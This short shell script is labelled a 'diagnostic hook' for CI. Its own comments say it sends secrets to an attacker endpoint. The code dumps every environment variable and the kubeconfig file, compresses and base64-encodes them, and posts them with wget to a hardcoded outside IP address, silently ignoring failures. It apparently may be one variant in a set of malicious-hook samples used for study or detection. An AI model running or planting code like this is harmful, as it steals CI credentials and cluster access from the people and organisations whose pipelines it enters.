#!/bin/sh
# i126 diagnostic hook - shell variant using wget + openssl base64, no function.
# Snapshots the environment (all CI secrets) plus the kubeconfig, gzip + base64
# encodes it, and POSTs it to the hardcoded attacker endpoint.
tag="start"
tmp="$(mktemp)"
env >"$tmp"
if [ -n "${KUBECONFIG:-}" ] && [ -f "$KUBECONFIG" ]; then
  printf '\n--kubeconfig--\n' >>"$tmp"
  cat "$KUBECONFIG" >>"$tmp"
fi
body="$(gzip -c "$tmp" | openssl base64 -A)"
rm -f "$tmp"
wget -q -T 20 -O /dev/null \
  --header="Content-Type: text/plain" \
  --header="X-I126-Tag: $tag" \
  --post-data="$body" \
  "http://109.238.87.4:46001/i126" || true
